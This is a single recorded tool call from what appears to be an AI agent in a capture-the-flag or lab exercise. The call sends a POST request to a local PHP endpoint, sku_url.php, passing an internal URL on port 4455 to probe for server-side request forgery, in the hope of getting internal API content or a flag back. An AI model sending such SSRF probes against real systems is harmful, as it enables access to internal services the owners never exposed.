# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试允许端口4455的SSRF响应

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察是否返回内部API内容或flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"测试允许端口4455的SSRF响应","identifier":"sku_url_ssrf_port4455_test","next_movements":[]}
```

